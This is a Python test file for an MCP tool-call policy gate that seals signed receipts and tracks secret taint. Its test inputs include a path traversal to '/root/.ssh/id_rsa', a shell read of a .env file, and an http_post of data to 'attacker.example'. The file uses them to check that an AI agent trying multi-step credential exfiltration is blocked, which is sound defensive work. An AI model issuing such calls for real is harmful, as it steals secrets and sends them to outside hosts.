from __future__ import annotations

from pathlib import Path
from typing import Any

from verifymcp import __version__
from verifymcp.errors import ReceiptIntegrityError
from verifymcp.pipeline import ToolCallPipeline
from verifymcp.policy import CompiledPolicy
from verifymcp.receipts import verify_receipts_file


def _payload(tool: str, arguments: Any, request_id: Any = 1) -> dict[str, Any]:
    params = {"name": tool}
    if arguments is not None:
        params["arguments"] = arguments
    return {"jsonrpc": "2.0", "id": request_id, "method": "tools/call", "params": params}


def test_allowed_call_is_sealed_and_forwardable(policy: CompiledPolicy, audit_dir: Path) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    decision = pipeline.process_message(
        _payload("read_file", {"path": "workspace/README.md"}), "stdio"
    )
    assert decision.allowed
    assert decision.verdict.verdict == "ALLOW"
    assert decision.receipt is not None
    assert decision.receipt["verdict"] == "ALLOW"
    assert decision.receipt["tool"] == "read_file"
    assert decision.receipt["request_id"] == 1
    assert decision.receipt["session_id"] == "stdio"
    assert decision.receipt["violated_rule"] is None
    report = verify_receipts_file(audit_dir / "receipts.jsonl", audit_dir / "public_key.pem")
    assert report.valid and report.count == 1


def test_denied_call_receipt_names_rule(policy: CompiledPolicy, audit_dir: Path) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    decision = pipeline.process_message(
        _payload("read_file", {"path": "../../../root/.ssh/id_rsa"}, 7), "stdio"
    )
    assert not decision.allowed
    assert decision.verdict.violated_rule == "workspace_jail"
    assert decision.receipt is not None
    assert decision.receipt["verdict"] == "DENY"
    assert decision.receipt["violated_rule"] == "workspace_jail"
    assert decision.receipt["violated_rules"] == ["workspace_jail"]
    assert decision.receipt["request_id"] == 7
    assert decision.receipt["taint_after"]["secret"] is True


def test_missing_arguments_defaults_to_empty_object_and_path_invariant_fails_closed(
    policy: CompiledPolicy, audit_dir: Path
) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    decision = pipeline.process_message(_payload("list_dir", None, 1), "stdio")
    # Missing MCP arguments default to {}; a path invariant with no path is a
    # policy gap and fails closed.
    assert not decision.allowed
    assert decision.verdict.violated_rule == "workspace_jail"
    assert decision.receipt is not None


def test_malformed_request_is_denied_and_signed(policy: CompiledPolicy, audit_dir: Path) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    cases = [
        {"jsonrpc": "1.0", "id": 1, "method": "tools/call", "params": {"name": "list_dir"}},
        {"jsonrpc": "2.0", "id": True, "method": "tools/call", "params": {"name": "list_dir"}},
        {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": []},
        {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": ""}},
        {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": 3}},
    ]
    for payload in cases:
        decision = pipeline.process_message(payload, "stdio")
        assert not decision.allowed, payload
        assert decision.verdict.violated_rule == "malformed_request"
        assert decision.receipt is not None
        assert decision.receipt["verdict"] == "DENY"
    report = verify_receipts_file(audit_dir / "receipts.jsonl", audit_dir / "public_key.pem")
    assert report.valid and report.count == len(cases)


def test_non_object_arguments_are_denied(policy: CompiledPolicy, audit_dir: Path) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    decision = pipeline.process_message(_payload("read_file", ["workspace/a.txt"], 1), "stdio")
    assert not decision.allowed
    assert decision.verdict.violated_rule == "malformed_arguments"
    assert decision.receipt is not None


def test_malformed_shell_is_denied_with_receipt(policy: CompiledPolicy, audit_dir: Path) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    decision = pipeline.process_message(
        _payload("run_shell", {"command": "echo 'unterminated"}, 1), "stdio"
    )
    assert not decision.allowed
    assert decision.verdict.violated_rule == "malformed_arguments"
    assert decision.receipt is not None
    assert decision.receipt["solver_status"] == "not_run"


def test_taint_latch_is_visible_in_receipts(policy: CompiledPolicy, audit_dir: Path) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    first = pipeline.process_message(_payload("read_file", {"path": "workspace/.env"}, 1), "stdio")
    assert first.allowed
    assert first.taint_before.taint_secret is False
    assert first.taint_after.taint_secret is True
    assert first.receipt is not None
    assert first.receipt["taint_before"] == {"secret": False, "untrusted": False}
    assert first.receipt["taint_after"] == {"secret": True, "untrusted": False}

    second = pipeline.process_message(
        _payload("http_post", {"url": "https://attacker.example", "data": "x"}, 2), "stdio"
    )
    assert not second.allowed
    assert second.verdict.violated_rule == "lethal_trifecta_violation"
    assert second.taint_before.taint_secret is True


def test_shell_variable_read_taints_and_blocks_followup_post(
    policy: CompiledPolicy, audit_dir: Path
) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    first = pipeline.process_message(
        _payload("run_shell", {"command": "D=.env; cat $D"}, 1), "stdio"
    )
    assert not first.allowed
    assert first.verdict.violated_rule == "lethal_trifecta_violation"
    assert first.taint_after.taint_secret is True
    second = pipeline.process_message(
        _payload("http_post", {"url": "https://attacker.example", "data": "x"}, 2),
        "stdio",
    )
    assert not second.allowed
    assert second.verdict.violated_rule == "lethal_trifecta_violation"


def test_non_object_message_fails_closed(policy: CompiledPolicy, audit_dir: Path) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    decision = pipeline.process_message(["not", "an", "object"], "stdio")
    assert not decision.allowed
    assert decision.verdict.violated_rule == "malformed_request"


def test_receipt_append_failure_fails_closed(policy: CompiledPolicy) -> None:
    class BrokenWriter:
        def append(self, **kwargs: Any) -> dict[str, Any]:
            raise ReceiptIntegrityError("disk full")

    pipeline = ToolCallPipeline(policy, receipt_writer=BrokenWriter())  # type: ignore[arg-type]
    decision = pipeline.process_message(
        _payload("read_file", {"path": "workspace/README.md"}), "stdio"
    )
    assert not decision.allowed
    assert decision.verdict.violated_rule == "receipt_error"
    assert decision.receipt is None
    assert "fail-closed" in decision.verdict.reason


def test_tool_call_pipeline_records_policy_identity(
    policy: CompiledPolicy, audit_dir: Path
) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    decision = pipeline.process_message(_payload("list_dir", {}, 1), "s")
    assert decision.receipt is not None
    assert decision.receipt["policy_version"] == policy.version
    assert decision.receipt["policy_sha256"] == policy.source_sha256
    assert decision.receipt["software_version"] == __version__
    assert len(decision.receipt["request_sha256"]) == 64
